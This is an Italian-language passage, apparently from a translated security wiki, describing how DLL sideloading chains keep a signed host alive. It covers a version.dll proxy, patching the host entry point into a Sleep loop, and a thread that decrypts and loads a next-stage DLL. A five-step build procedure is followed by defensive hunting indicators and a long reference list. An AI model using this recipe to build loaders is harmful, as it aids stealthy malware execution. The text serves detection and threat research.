Alcune catene di DLL sideloading aggiungono **accorgimenti per la stabilità** affinché l'host legittimo rimanga attivo abbastanza a lungo da caricare correttamente le fasi successive, invece di arrestarsi in modo anomalo dopo il caricamento della DLL malevola.<sup>[[11]](#references)</sup>

Schema osservato
- Collocare un EXE attendibile accanto a una DLL malevola con il nome della dipendenza attesa, come `version.dll`.
- La DLL malevola **inoltra tramite proxy tutti gli export attesi** alla DLL di sistema autentica (per esempio `%SystemRoot%\\System32\\version.dll`), così la risoluzione degli import riesce comunque e il processo host continua a funzionare.
- Dopo il caricamento, la DLL malevola **modifica l'entry point dell'host** affinché il thread principale entri in un ciclo infinito su `Sleep`, invece di terminare o eseguire percorsi di codice che farebbero terminare il processo.
- Un nuovo thread svolge il lavoro malevolo vero e proprio: decifra il nome o il percorso della DLL della fase successiva (RC4/XOR sono comuni), quindi la avvia con `LoadLibrary`.

Perché è importante
- Il normale proxying delle DLL preserva la compatibilità delle API, ma non garantisce che l'host rimanga attivo abbastanza a lungo per le fasi successive.
- Mantenere il thread principale in attesa su `Sleep(INFINITE)` è un modo semplice per mantenere il processo firmato residente mentre il loader esegue la decifratura, la preparazione delle fasi successive o l'inizializzazione della connessione di rete in un thread di lavoro.
- Cercare soltanto un `DllMain` sospetto può non rilevare questo schema se il comportamento rilevante si verifica dopo la modifica dell'entry point dell'host e l'avvio di un thread secondario.

Procedura essenziale
1. Copiare l'EXE dell'host firmato e individuare la DLL che risolve dalla directory locale.
2. Creare una DLL proxy che esporti le stesse funzioni e le inoltri alla DLL legittima.
3. In `DllMain(DLL_PROCESS_ATTACH)`, creare un thread di lavoro.
4. Da quel thread, modificare l'entry point dell'host o la routine di avvio del thread principale affinché entri in un ciclo su `Sleep`.
5. Decifrare il nome o la configurazione della DLL della fase successiva e chiamare `LoadLibrary`, oppure caricare manualmente il payload in memoria.

Punti di indagine difensiva
- Processi firmati che caricano `version.dll` o librerie altrettanto comuni dalla propria directory applicativa anziché da `System32`.
- Modifiche alla memoria in corrispondenza dell'entry point del processo poco dopo il caricamento dell'immagine, in particolare salti o chiamate reindirizzati a `Sleep`/`SleepEx`.
- Thread creati da una DLL proxy che chiamano immediatamente `LoadLibrary` su una seconda DLL il cui nome è stato decifrato.
- DLL proxy che replicano tutti gli export, collocate accanto agli eseguibili dei fornitori in directory di preparazione scrivibili come `ProgramData`, `%TEMP%` o percorsi di archivi estratti.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Red Canary – Approfondimenti di intelligence: gennaio 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Escalation dei privilegi tramite TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL hijacking in Windows. Semplice esempio in C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore distribuisce nuovo malware che prende di mira l'Europa](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: quando il DLL hijacking incontra gli strumenti di supporto di Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Sosia digitali: anatomia dell'evoluzione delle campagne di impersonificazione che distribuiscono Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Interessi convergenti: analisi dei cluster di minacce che prendono di mira un governo del Sud-est asiatico](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Dentro Ink Dragon: alla scoperta della rete di relay e del funzionamento interno di un'operazione offensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La backdoor Chrysalis: un'analisi approfondita del toolkit di Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → catena di DLL hijacking](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Monitoraggio delle campagne di spionaggio del 2026 dell'APT iraniano Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – elemento `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – elemento `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – elemento `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – elemento `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – elemento `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – elemento `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Fast and Furious: le operazioni di Nimbus Manticore durante il conflitto iraniano](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Azioni delle attività](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 prende di mira governi e infrastrutture critiche del Sud-est asiatico](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Ricostruzione e rilevamento del DLL search-order hijacking in Windows con Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Creazione di librerie native con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Export nativi con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Ordine di ricerca delle librerie a collegamento dinamico](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Formato PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Alla scoperta di una variante di SectopRAT incorporata in software legittimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Il furto di LIGHTSHOW (prima parte)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operazione FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader, framework di caricamento .NET basato su XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks sfrutta il meccanismo di promozione del marchio di Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
